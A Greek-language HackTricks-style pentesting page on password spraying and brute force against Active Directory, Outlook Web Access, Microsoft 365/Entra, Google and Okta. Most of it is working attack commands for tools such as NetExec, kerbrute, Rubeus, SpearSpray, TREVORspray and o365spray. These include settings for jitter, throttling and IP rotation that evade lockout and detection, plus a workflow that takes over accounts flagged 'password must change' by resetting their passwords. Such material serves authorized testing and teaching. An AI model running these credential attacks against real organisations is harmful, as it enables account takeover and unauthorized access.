# Password Spraying / Brute Force

{{#include ../../banners/hacktricks-training.md}}


## **Password Spraying**

Αφού βρείτε αρκετά **έγκυρα ονόματα χρήστη**, μπορείτε να δοκιμάσετε τους πιο **συνηθισμένους κωδικούς πρόσβασης** (λάβετε υπόψη την πολιτική κωδικών πρόσβασης του περιβάλλοντος) για καθέναν από τους χρήστες που εντοπίσατε.\
Από **προεπιλογή**, το **ελάχιστο** **μήκος** **κωδικού πρόσβασης** είναι **7**.

Λίστες με συνηθισμένα ονόματα χρήστη θα μπορούσαν επίσης να είναι χρήσιμες: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Λάβετε υπόψη ότι **θα μπορούσατε να κλειδώσετε κάποιους λογαριασμούς αν δοκιμάσετε αρκετούς λανθασμένους κωδικούς πρόσβασης** (από προεπιλογή, περισσότερους από 10).

### <span class="translation-source-anchor" id="λήψη-password-policy"></span><span class="translation-source-anchor" id="get-password-policy"></span>Λήψη πολιτικής κωδικών πρόσβασης

Αν έχετε διαπιστευτήρια χρήστη ή ένα shell ως χρήστης τομέα, μπορείτε να **λάβετε την πολιτική κωδικών πρόσβασης με**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Εκμετάλλευση από Linux (ή όλα)

- Χρησιμοποιώντας **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Χρήση του **NetExec (διάδοχος του CME)** για στοχευμένο spraying χαμηλού θορύβου μέσω SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Χρησιμοποιώντας [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(μπορείτε να ορίσετε τον αριθμό των προσπαθειών για να αποφύγετε τα κλειδώματα):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Χρήση του [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (python) - ΔΕΝ ΣΥΝΙΣΤΑΤΑΙ, ΜΕΡΙΚΕΣ ΦΟΡΕΣ ΔΕΝ ΛΕΙΤΟΥΡΓΕΙ<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Με τη μονάδα `scanner/smb/smb_login` του **Metasploit**:

![Ψεκασμός κωδικών πρόσβασης - Επίθεση brute-force: Με τη μονάδα scanner/smb/smb login του Metasploit](<../../images/image (745).png>)

- Με χρήση του **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Από Windows

- Με έκδοση του [Rubeus](https://github.com/Zer1t0/Rubeus) που περιλαμβάνει το module brute:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Με το [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (Από προεπιλογή, μπορεί να δημιουργήσει χρήστες από τον τομέα και θα λάβει την πολιτική κωδικών πρόσβασης από τον τομέα και θα περιορίσει τις προσπάθειες σύμφωνα με αυτήν):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Με [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Εντοπισμός και ανάληψη ελέγχου λογαριασμών «Ο κωδικός πρόσβασης πρέπει να αλλάξει στην επόμενη σύνδεση» (SAMR)

Μια τεχνική χαμηλού θορύβου είναι να γίνει password spraying με έναν ακίνδυνο/κενό κωδικό πρόσβασης και να εντοπιστούν οι λογαριασμοί που επιστρέφουν STATUS_PASSWORD_MUST_CHANGE, κάτι που υποδεικνύει ότι ο κωδικός πρόσβασης έχει λήξει αναγκαστικά και μπορεί να αλλάξει χωρίς να είναι γνωστός ο παλιός.<sup>[[9]](#references)[[10]](#references)</sup>

Ροή εργασίας:
- Απαριθμήστε τους χρήστες (brute force RID μέσω SAMR) για να δημιουργήσετε τη λίστα στόχων:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Κάντε spraying με κενό κωδικό πρόσβασης και συνεχίστε όταν υπάρχουν επιτυχίες, για να εντοπίσετε λογαριασμούς των οποίων ο κωδικός πρόσβασης πρέπει να αλλάξει κατά την επόμενη σύνδεση:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Για κάθε επιτυχημένο εύρημα, αλλάξτε τον κωδικό πρόσβασης μέσω SAMR με το module του NetExec (δεν απαιτείται ο παλιός κωδικός πρόσβασης όταν είναι ενεργοποιημένη η ρύθμιση «must change»):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Λειτουργικές σημειώσεις:
- Βεβαιωθείτε ότι το ρολόι του κεντρικού υπολογιστή σας είναι συγχρονισμένο με το DC πριν από λειτουργίες που βασίζονται στο Kerberos: `sudo ntpdate <dc_fqdn>`.
- Ένα [+] χωρίς (Pwn3d!) σε ορισμένες μονάδες (π.χ. RDP/WinRM) σημαίνει ότι τα διαπιστευτήρια είναι έγκυρα, αλλά ο λογαριασμός δεν έχει δικαιώματα διαδραστικής σύνδεσης.

## <span class="translation-source-anchor" id="brute-force"></span>Επίθεση Brute Force

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="password-spraying-pre-auth-με-kerberos-στόχευση-μέσω-ldap-και-throttling-με-επίγνωση-pso-spearspray"></span><span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Password spraying με βάση το Kerberos pre-auth, στόχευση μέσω LDAP και throttling με επίγνωση των PSO (SpearSpray)

Το password spraying με βάση το Kerberos pre-auth μειώνει τον θόρυβο σε σύγκριση με προσπάθειες σύνδεσης μέσω SMB/NTLM/LDAP και ευθυγραμμίζεται καλύτερα με τις πολιτικές κλειδώματος λογαριασμών του AD. Το SpearSpray συνδυάζει στόχευση μέσω LDAP, μηχανή μοτίβων και επίγνωση των πολιτικών (πολιτική domain + PSO + περιθώριο badPwdCount), ώστε να εκτελεί password spraying με ακρίβεια και ασφάλεια. Μπορεί επίσης να επισημαίνει παραβιασμένους principals στο Neo4j για pathing στο BloodHound.<sup>[[1]](#references)</sup>

Βασικές ιδέες:
- Ανακάλυψη χρηστών μέσω LDAP με σελιδοποίηση και υποστήριξη LDAPS, με δυνατότητα χρήσης προσαρμοσμένων φίλτρων LDAP.
- Φιλτράρισμα με βάση την πολιτική κλειδώματος λογαριασμών του domain και τα PSO, ώστε να διατηρείται ένα ρυθμιζόμενο περιθώριο προσπαθειών (threshold) και να αποφεύγεται το κλείδωμα χρηστών.
- Επικύρωση Kerberos pre-auth με γρήγορα bindings gssapi (δημιουργεί συμβάντα 4768/4771 στους DC αντί για 4625).
- Δημιουργία κωδικών πρόσβασης ανά χρήστη, βάσει μοτίβων, με χρήση μεταβλητών όπως ονόματα και χρονικές τιμές που προκύπτουν από το pwdLastSet κάθε χρήστη.
- Έλεγχος ρυθμού διεκπεραίωσης μέσω threads, jitter και μέγιστου αριθμού αιτημάτων ανά δευτερόλεπτο.
- Προαιρετική ενσωμάτωση με το Neo4j για επισήμανση των χρηστών που έχουν παραβιαστεί στο BloodHound.

Βασική χρήση και ανακάλυψη:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Στόχευση και έλεγχος μοτίβων:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Μηχανισμοί ελέγχου αφάνειας και ασφάλειας:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Εμπλουτισμός Neo4j/BloodHound:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Επισκόπηση συστήματος μοτίβων (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Οι διαθέσιμες μεταβλητές περιλαμβάνουν:
- {name}, {samaccountname}
- Χρονικά στοιχεία από το pwdLastSet (ή το whenCreated) κάθε χρήστη: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Βοηθητικά στοιχεία σύνθεσης και διακριτικό οργανισμού: {separator}, {suffix}, {extra}

Λειτουργικές σημειώσεις:

- Προτιμήστε να υποβάλλετε ερωτήματα στον PDC-emulator με -dc, για να διαβάζετε τις πιο έγκυρες πληροφορίες για τα badPwdCount και τις πολιτικές.
- Οι επαναφορές του badPwdCount ενεργοποιούνται στην επόμενη προσπάθεια μετά το χρονικό παράθυρο παρατήρησης· χρησιμοποιήστε το όριο και τον χρονισμό για να παραμείνετε ασφαλείς.
- Οι προσπάθειες Kerberos pre-auth καταγράφονται στα δεδομένα τηλεμετρίας του DC ως 4768/4771· χρησιμοποιήστε jitter και rate-limiting για να ενσωματωθείτε στην κανονική δραστηριότητα.

> Συμβουλή: Το προεπιλεγμένο μέγεθος σελίδας LDAP του SpearSpray είναι 200· προσαρμόστε το με -lps, αν χρειάζεται.

## Outlook Web Access

Υπάρχουν πολλά εργαλεία για p**assword spraying στο Outlook**.

- Με το [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- Με το [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Με το [Ruler](https://github.com/sensepost/ruler) (αξιόπιστο!)<sup>[[5]](#references)</sup>
- Με το [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (Powershell)
- Με το [MailSniper](https://github.com/dafthack/MailSniper) (Powershell)

Για να χρησιμοποιήσετε οποιοδήποτε από αυτά τα εργαλεία, χρειάζεστε μια λίστα χρηστών και έναν κωδικό πρόσβασης ή μια μικρή λίστα κωδικών πρόσβασης για το password spraying.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

Για cloud spraying, προσδιορίστε πρώτα αν ο tenant είναι **διαχειριζόμενος**, **ομοσπονδοποιημένος** ή **υβριδικός**, επειδή το endpoint και η συμπεριφορά κλειδώματος μπορεί να διαφέρουν από το on-prem AD. Στο Microsoft Entra, το **Smart Lockout** αλλάζει τον τρόπο με τον οποίο οι επαναλαμβανόμενες εικασίες καταναλώνουν το όριο κλειδώματος:<sup>[[7]](#references)</sup>

- Η επανάληψη του **ίδιου λανθασμένου κωδικού πρόσβασης** δεν συνεχίζει να αυξάνει τον μετρητή κλειδώματος, αλλά η δοκιμή **νέων υποψηφίων** τον αυξάνει.
- Οι **οικείες** και οι **μη οικείες** τοποθεσίες έχουν **ξεχωριστούς** μετρητές.
- Οι tenant που χρησιμοποιούν **pass-through authentication (PTA)** δεν επωφελούνται από την παρακολούθηση hash λανθασμένων κωδικών πρόσβασης, οπότε αντιμετωπίστε τους περισσότερο σαν κλασικούς στόχους ευαίσθητους στο κλείδωμα.

Στην πράξη, κάντε **έναν ψεκασμό κωδικού πρόσβασης ανά γύρο**, αφήστε αρκετό χρόνο μεταξύ των γύρων και προτιμήστε εργαλεία που μπορούν να εντοπίσουν την πραγματική ροή ελέγχου ταυτότητας του tenant προτού στείλουν εικασίες.

- Με το [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray), μπορείτε να κάνετε αναγνώριση του tenant, να εντοπίσετε το `token_endpoint`, να κάνετε ψεκασμό σε `msol`/`adfs`/`owa`/`okta` και να δρομολογείτε την κίνηση εναλλάξ μέσω πολλαπλών εξερχόμενων IP:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Με το [**Spray365**](https://github.com/MarkoH17/Spray365), μπορείτε να προδημιουργήσετε ένα **σχέδιο εκτέλεσης** που μπορεί να συνεχιστεί, να τυχαιοποιήσετε τη σειρά αυθεντικοποίησης και να επιβάλετε μια **ελάχιστη καθυστέρηση ανά χρήστη**, ώστε να παραμένετε εκτός του παραθύρου κλειδώματος:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Με το [**o365spray**](https://github.com/0xZDH/o365spray), μπορείτε να επικυρώσετε τον tenant, να απαριθμήσετε χρήστες με modules όπως το `onedrive` και να κάνετε spraying μέσω `oauth2` ή `adfs`, διατηρώντας **μία προσπάθεια ανά χρήστη** ανά περίοδο κλειδώματος. Αν έχετε ήδη ένα FireProx API, περάστε το με το `--proxy-url` για να κατανείμετε τις IP προέλευσης:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Η πρόσφατη πρακτική των operators στρέφεται επίσης προς το **κατανεμημένο password spraying μέσω cloud**. Το [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) υποστηρίζει χρονικά παράθυρα, ανακάτεμα κωδικών πρόσβασης, password spraying σε ADFS/M365 και αυτόματη εξαγωγή δεδομένων μετά τον έλεγχο ταυτότητας. Πρόσφατη κατάχρηση στον πραγματικό κόσμο χρησιμοποίησε επίσης **enumeration λογαριασμών μέσω του Microsoft Teams API** και **εναλλαγή περιοχών AWS** για να διασπείρει κύματα password spraying σε πολλαπλές γεωγραφικές περιοχές προέλευσης.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="αναφορές"></span><span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [SpearSpray – Ενισχύστε το password spraying στο Active Directory με πληροφορίες χρηστών](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Brute force επιθέσεις Kerberos με Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Εργαλείο password spraying για διαπιστευτήρια Active Directory](https://github.com/Greenwolf/Spray)
- [4] [Password spraying στο Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Password spraying στο Outlook Web Access: απομακρυσμένο κέλυφος](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Password spraying και άλλα ενδιαφέροντα με το RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Έξυπνο κλείδωμα λογαριασμού Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: Οι επιτιθέμενοι εξαπολύουν το TeamFiltration: καμπάνια κατάληψης λογαριασμών](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: από το password spraying σε gMSA και έπειτα σε DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — Ανώνυμο LDAP → Password spraying → SeBackupPrivilege → Διαχειριστής τομέα](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
